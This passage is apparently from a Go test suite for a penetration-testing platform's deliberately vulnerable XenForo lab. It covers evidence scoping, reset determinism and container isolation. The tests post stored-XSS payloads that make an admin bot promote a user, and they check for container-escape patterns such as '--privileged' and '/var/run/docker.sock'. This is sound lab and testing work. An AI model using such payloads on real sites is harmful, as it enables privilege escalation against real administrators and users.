		require.Equal(t, account.ID, initial.Users[i].ID)
		require.Equal(t, account.Username, initial.Users[i].Username)
		require.Equal(t, account.Role, initial.Users[i].Role)
	}
	initialJSON, err := json.Marshal(initial)
	require.NoError(t, err)
	require.Len(t, initial.Posts, 2)
	require.Empty(t, initial.Reports)
	require.Empty(t, initial.AdminActions)
	require.Empty(t, initial.XSSExecutions)

	// Mutate fixture state through the post/report/admin-bot flow.
	postID, err := f.PostAsUserInThread(ctx, "alice", "thread-1", `<script>fetch('/admin/user/1')</script>`)
	require.NoError(t, err)
	require.Equal(t, "post-3", postID)
	require.NoError(t, f.ReportPost(ctx, "alice", postID, "xss"))
	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	mutated, err := f.State(ctx)
	require.NoError(t, err)
	require.Len(t, mutated.Posts, 3)
	require.Len(t, mutated.Reports, 1)
	require.NotEmpty(t, mutated.AdminActions)

	// Reset restores the exact deterministic seed state and ID sequence.
	require.NoError(t, f.Reset(ctx))
	resetState, err := f.State(ctx)
	require.NoError(t, err)
	resetJSON, err := json.Marshal(resetState)
	require.NoError(t, err)
	require.Equal(t, string(initialJSON), string(resetJSON))

	postID, err = f.PostAsUserInThread(ctx, "alice", "thread-1", "again")
	require.NoError(t, err)
	require.Equal(t, "post-3", postID, "reset must restore deterministic post id sequence")
	require.NoError(t, Seed(ctx, f.BaseURL))
	resetState, err = f.State(ctx)
	require.NoError(t, err)
	resetJSON, err = json.Marshal(resetState)
	require.NoError(t, err)
	require.Equal(t, string(initialJSON), string(resetJSON))
}

func TestXenForoEvidenceScope(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	require.NoError(t, f.Seed(ctx))

	token, err := f.Login(ctx, "alice", "alice-lab-pass")
	require.NoError(t, err)
	payload := `<script>fetch('/admin/user/1',{method:'POST',body:'action=promote'})</script>`
	require.NoError(t, f.PostAsUser(ctx, "alice", payload))
	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	state, err := f.State(ctx)
	require.NoError(t, err)
	stateJSON, err := json.Marshal(state)
	require.NoError(t, err)

	// Missing or mismatched bindings and operator secret class fail closed.
	baseCapture := evidence.Capture{
		EngagementID: f.engagementID, RunID: f.runID, NodeID: "node-xf-1",
		ArtifactID: f.artifactID, CaptureSource: "lab-xenforo",
		ScopeRef: f.scopeRef, ApprovalID: f.approvalID,
		Class: domain.SecretClassTargetEvidence, Kind: domain.EvidenceKindSessionToken,
		Encoding: "utf-8", Raw: []byte(token),
	}
	missingApproval := baseCapture
	missingApproval.ApprovalID = ""
	_, err = f.evStore.Capture(ctx, missingApproval)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))

	missingScope := baseCapture
	missingScope.ScopeRef = ""
	_, err = f.evStore.Capture(ctx, missingScope)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))

	wrongApproval := baseCapture
	wrongApproval.ApprovalID = "apr-missing"
	_, err = f.evStore.Capture(ctx, wrongApproval)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))

	wrongArtifact := baseCapture
	wrongArtifact.ArtifactID = "app-missing"
	_, err = f.evStore.Capture(ctx, wrongArtifact)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))

	operatorClass := baseCapture
	operatorClass.Class = domain.SecretClassOperator
	_, err = f.evStore.Capture(ctx, operatorClass)
	require.Equal(t, platform.CodeOperatorSecretDetected, platform.Code(err))

	// Capture all four proof artifacts: session token, XSS payload, DB rows and
	// admin state, then prove encrypted storage and raw authorized readability.
	evToken := f.captureProof(t, domain.EvidenceKindSessionToken, []byte(token))
	evPayload := f.captureProof(t, domain.EvidenceKindUserData, []byte(payload))
	evRows := f.captureProof(t, domain.EvidenceKindDBDump, stateJSON)
	adminJSON, err := json.Marshal(state.AdminActions)
	require.NoError(t, err)
	evAdmin := f.captureProof(t, domain.EvidenceKindOther, adminJSON)

	proofs := []struct {
		ev  domain.TargetEvidence
		raw []byte
	}{
		{evToken, []byte(token)},
		{evPayload, []byte(payload)},
		{evRows, stateJSON},
		{evAdmin, adminJSON},
	}
	for _, proof := range proofs {
		require.Equal(t, domain.SecretClassTargetEvidence, proof.ev.SecretClass)
		require.True(t, proof.ev.Exempt)
		require.Equal(t, "evidence_raw:read", proof.ev.AccessPolicy)
		require.Equal(t, sha256Ref(proof.raw), proof.ev.PlaintextSHA256)
		require.NotEqual(t, proof.ev.PlaintextSHA256, proof.ev.CiphertextSHA256)
		require.Equal(t, proof.raw, f.openRaw(t, proof.ev.ID))
		f.assertNotInEvidenceStore(t, proof.raw)
	}

	// Report appendix can read raw proof through the scoped exemption.
	appendix := &evidence.AppendixSource{Reader: f.evStore, Exempt: f.exempt, Base: f.base}
	rendered, err := appendix.Build(ctx, f.engagementID, []string{evToken.ID, evPayload.ID, evAdmin.ID})
	require.NoError(t, err)
	require.Contains(t, rendered, token)
	require.Contains(t, rendered, payload)
	require.Contains(t, rendered, "promote")

	// Evidence captured for another engagement fails scope binding.
	require.NoError(t, f.records.CreateEngagement(ctx, domain.Engagement{
		ID: "eng-other", Name: "other", Client: "owner", AuthorizedBy: "owner",
		Status: domain.EngagementDraft, CreatedAt: time.Now().UTC(), UpdatedAt: time.Now().UTC(),
	}))
	otherCapture := baseCapture
	otherCapture.EngagementID = "eng-other"
	_, err = f.evStore.Capture(ctx, otherCapture)
	require.Equal(t, platform.CodeTargetEvidenceScopeDenied, platform.Code(err))
}

func composeStringList(t *testing.T, m map[string]any, key string) []string {
	t.Helper()
	raw, ok := m[key]
	if !ok {
		return nil
	}
	list, ok := raw.([]any)
	require.True(t, ok, "%s must be a list", key)
	out := make([]string, 0, len(list))
	for _, item := range list {
		s, ok := item.(string)
		require.True(t, ok, "%s entries must be strings", key)
		out = append(out, s)
	}
	return out
}

func TestXenForoComposeIsolation(t *testing.T) {
	root := repoRoot()
	data, err := os.ReadFile(filepath.Join(root, "compose.yaml"))
	require.NoError(t, err)
	var doc map[string]any
	require.NoError(t, yaml.Unmarshal(data, &doc))
	services, ok := doc["services"].(map[string]any)
	require.True(t, ok, "compose.yaml must define services")

	rawLab, ok := services["lab-xenforo"]
	require.True(t, ok, "compose.yaml must define the opt-in lab-xenforo service")
	lab, ok := rawLab.(map[string]any)
	require.True(t, ok)
	require.Equal(t, []string{"lab-v4-xenforo"}, composeStringList(t, lab, "profiles"))
	require.Equal(t, "pwnix-lab-xenforo:local", lab["image"])
	require.Equal(t, true, lab["read_only"])
	require.NotContains(t, lab, "privileged")
	require.NotContains(t, lab, "volumes")
	require.NotContains(t, lab, "devices")
	require.NotEqual(t, "host", lab["network_mode"])
	require.Equal(t, []string{"lab-v4-xenforo"}, composeStringList(t, lab, "networks"))
	require.Contains(t, composeStringList(t, lab, "cap_drop"), "ALL")
	securityOpt := composeStringList(t, lab, "security_opt")
	require.Contains(t, securityOpt, "no-new-privileges:true")

	portsRaw, ok := lab["ports"].([]any)
	require.True(t, ok, "lab-xenforo must publish only a loopback port")
	require.Len(t, portsRaw, 1)
	port, ok := portsRaw[0].(string)
	require.True(t, ok)
	require.Equal(t, "127.0.0.1:18091:8080", port)
	require.NotContains(t, port, "0.0.0.0")
	require.True(t, strings.HasPrefix(port, "127.0.0.1:"))

	build, ok := lab["build"].(map[string]any)
	require.True(t, ok)
	require.Equal(t, ".", build["context"])
	require.Equal(t, "docker/lab-xenforo/Dockerfile", build["dockerfile"])

	networks, ok := doc["networks"].(map[string]any)
	require.True(t, ok)
	labNet, ok := networks["lab-v4-xenforo"].(map[string]any)
	require.True(t, ok, "lab-v4-xenforo network must be defined")
	require.Equal(t, true, labNet["internal"], "lab-v4-xenforo must be internal-only")
	require.False(t, composeStringList(t, lab, "networks")[0] == "control")
	require.False(t, composeStringList(t, lab, "networks")[0] == "dind-net")

	rawAPK, ok := services["lab-xenforo-apk"]
	require.True(t, ok, "compose.yaml must define the opt-in lab-xenforo-apk build service")
	apk, ok := rawAPK.(map[string]any)
	require.True(t, ok)
	require.Equal(t, []string{"lab-v4-xenforo-apk"}, composeStringList(t, apk, "profiles"))
	require.Equal(t, "pwnix-lab-xenforo-apk:local", apk["image"])
	require.NotContains(t, apk, "ports")
	require.NotContains(t, apk, "privileged")
	require.NotContains(t, apk, "volumes")
	require.NotContains(t, apk, "devices")
	require.Equal(t, "none", apk["network_mode"])
	require.Equal(t, true, apk["read_only"])
	apkBuild, ok := apk["build"].(map[string]any)
	require.True(t, ok)
	require.Equal(t, "docker/lab-xenforo-apk/Dockerfile", apkBuild["dockerfile"])
	args, ok := apkBuild["args"].(map[string]any)
	require.True(t, ok)
	require.Equal(t, "${PWNIX_V4_ANDROID_LIVE:-0}", args["PWNIX_ANDROID_LIVE"])

	// Only dind may ever be privileged; lab profile services never use host
	// networking, host mounts or non-loopback published ports.
	for name, raw := range services {
		svc, ok := raw.(map[string]any)
		require.True(t, ok, name)
		if svc["privileged"] == true {
			require.Equal(t, "dind", name, "only dind may be privileged")
		}
		if name == "lab-xenforo" || name == "lab-xenforo-apk" {
			require.NotEqual(t, "host", svc["network_mode"], name)
			require.NotContains(t, svc, "volumes", name)
		}
	}

	// Compose lab service definitions contain no external hosts other than
	// loopback health checks.
	labDefs, err := yaml.Marshal(map[string]any{"lab-xenforo": lab, "lab-xenforo-apk": apk})
	require.NoError(t, err)
	urlRe := regexp.MustCompile(`https?://([^\s"/]+)`)
	matches := urlRe.FindAllStringSubmatch(string(labDefs), -1)
	for _, m := range matches {
		hostPort := m[1]
		host := strings.Split(hostPort, ":")[0]
		require.Contains(t, []string{"127.0.0.1", "localhost"}, host, "lab compose must not reference external host %q", hostPort)
	}

	// Seed SQL, server source and Dockerfiles are present and pinned/non-root.
	for _, rel := range []string{
		"docker/lab-xenforo/Dockerfile",
		"docker/lab-xenforo/main.go",
		"docker/lab-xenforo/seed.sql",
		"docker/lab-xenforo-apk/Dockerfile",
		"docker/lab-xenforo-apk/AndroidManifest.xml",
		"docker/lab-xenforo-apk/MainActivity.java",
		"docker/lab-xenforo-apk/settings.gradle",
		"docker/lab-xenforo-apk/build.gradle",
		"docker/lab-xenforo-apk/README.md",
	} {
		info, err := os.Stat(filepath.Join(root, rel))
		require.NoError(t, err, rel)
		require.Greater(t, info.Size(), int64(0), rel)
	}
	for _, rel := range []string{"docker/lab-xenforo/Dockerfile", "docker/lab-xenforo-apk/Dockerfile"} {
		raw, err := os.ReadFile(filepath.Join(root, rel))
		require.NoError(t, err)
		lower := strings.ToLower(string(raw))
		require.NotContains(t, lower, "privileged: true", rel)
		require.NotContains(t, lower, "--privileged", rel)
		require.NotContains(t, lower, "--network host", rel)
		require.NotContains(t, lower, "/var/run/docker.sock", rel)
		require.NotContains(t, lower, ":latest", rel)
		require.Contains(t, string(raw), "USER 65532:65532", rel)
	}
}

func TestXenForoLive(t *testing.T) {
	if os.Getenv("PWNIX_V4_LIVE") != "1" {
		t.Skip("PWNIX_V4_LIVE not set: live lab-xenforo fixture check skipped")
	}
	baseURL := strings.TrimSpace(os.Getenv("PWNIX_XENFORO_URL"))
	if baseURL == "" {
		baseURL = "http://127.0.0.1:18091"
	}
	if err := validateLabBaseURL(baseURL); err != nil {
		t.Skipf("lab-xenforo live fixture URL %q is not a lab-only loopback/internal URL: %v", baseURL, err)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	f := &XenForo{BaseURL: baseURL, AdminURL: baseURL + "/admin", SeedAccounts: DefaultXenForoAccounts()}
	if _, err := f.Healthz(ctx); err != nil {
		t.Skipf("lab-xenforo live fixture unreachable at %s: %v", baseURL, err)
	}
	require.NoError(t, f.Seed(ctx))
	require.NoError(t, f.PostAsUser(ctx, "alice", `<script>fetch('/admin/user/1')</script>`))
	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	require.True(t, f.AdminActionPersisted())
	require.NotRegexp(t, regexp.MustCompile(`(?i)https?://[^\s"']+`), f.PageSource())
	require.NoError(t, f.Reset(ctx))
}

func TestXenForoAndroidLive(t *testing.T) {
	if os.Getenv("PWNIX_V4_ANDROID_LIVE") != "1" {
		t.Skip("PWNIX_V4_ANDROID_LIVE not set: Android SDK live APK lane skipped")
	}
	path, ok := WebViewAPKPath()
	if !ok {
		t.Skip("Android SDK lane unavailable: WebView APK not built (build with PWNIX_V4_ANDROID_LIVE=1 docker compose --profile lab-v4-xenforo-apk build lab-xenforo-apk)")
	}
	require.NoError(t, validateAPKFile(path))
}
